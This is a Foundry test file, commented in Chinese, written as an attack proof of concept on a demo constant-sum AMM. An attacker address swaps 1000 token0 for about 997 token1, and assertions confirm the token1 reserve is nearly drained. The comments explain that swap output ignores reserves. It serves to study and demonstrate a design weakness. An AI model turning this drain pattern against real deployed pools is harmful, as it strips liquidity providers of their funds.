// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";
import "forge-std/console.sol";

// 使用命名导入，避免 CSAMM 内联的 IERC20 与 common/IERC20 同名冲突
import {ERC20} from "../../src/common/ERC20.sol";
import {CSAMM} from "../../src/csamm/CSAMM.sol";

/// @title CSAMMAttackTest —— 恒定和 AMM 储备被抽干的攻击 PoC
/// @notice LP 注入 1000e18 / 1000e18 初始流动性后，攻击者用 1000e18 token0
///         以近乎 1:1 的价格换走约 997e18 token1，把池子一侧几乎换空。
/// @dev 漏洞点：amountOut = amountIn * 997 / 1000 与储备无关，没有价格冲击。
///      外部若 token0 具有真实价值（例如 WETH），这就是一条无风险套利、
///      直至抽干对手方储备的路径。
contract CSAMMAttackTest is Test {
    ERC20 token0;
    ERC20 token1;
    CSAMM amm;

    address lp;
    address attacker;

    function setUp() public {
        token0 = new ERC20("Token0", "TKN0", 18);
        token1 = new ERC20("Token1", "TKN1", 18);
        amm = new CSAMM(address(token0), address(token1));

        lp = address(1);
        attacker = address(2);

        // LP 注入 1000e18 : 1000e18 的初始流动性
        token0.mint(lp, 1000 ether);
        token1.mint(lp, 1000 ether);
        vm.startPrank(lp);
        token0.approve(address(amm), type(uint256).max);
        token1.approve(address(amm), type(uint256).max);
        amm.addLiquidity(1000 ether, 1000 ether);
        vm.stopPrank();

        // 攻击者持有 1000e18 token0 并授权
        token0.mint(attacker, 1000 ether);
        vm.prank(attacker);
        token0.approve(address(amm), type(uint256).max);

        console.log("=== pool initialized ===");
        console.log("reserve0:", amm.reserve0());
        console.log("reserve1:", amm.reserve1());
    }

    /// @notice 攻击：用 1000e18 token0 单笔换走几乎全部 token1
    function testDrainReserveWithConstantSumSwap() public {
        uint256 res0Before = amm.reserve0();
        uint256 res1Before = amm.reserve1();

        console.log("=== before swap ===");
        console.log("reserve0:", res0Before);
        console.log("reserve1:", res1Before);
        console.log("attacker token0:", token0.balanceOf(attacker));
        console.log("attacker token1:", token1.balanceOf(attacker));

        // 单笔 1000e18 输入（与储备规模相同）
        vm.prank(attacker);
        uint256 amountOut = amm.swap(address(token0), 1000 ether);

        console.log("=== after swap ===");
        console.log("amountOut (token1 received):", amountOut);
        console.log("reserve0:", amm.reserve0());
        console.log("reserve1:", amm.reserve1());
        console.log("attacker token1:", token1.balanceOf(attacker));

        // 漏洞证明 1：输入 1000e18，输出 ≈997e18（仅扣 0.3% 手续费，无任何滑点）
        assertGt(amountOut, 950 ether, "almost 1:1, no price impact");
        // 漏洞证明 2：token1 储备几乎被抽干（1000e18 - 997e18 = 3e18）
        assertLt(amm.reserve1(), 10 ether, "token1 reserve drained");
        // 攻击者确实拿到了这些代币
        assertEq(token1.balanceOf(attacker), amountOut);
        assertEq(token0.balanceOf(attacker), 0);
    }
}
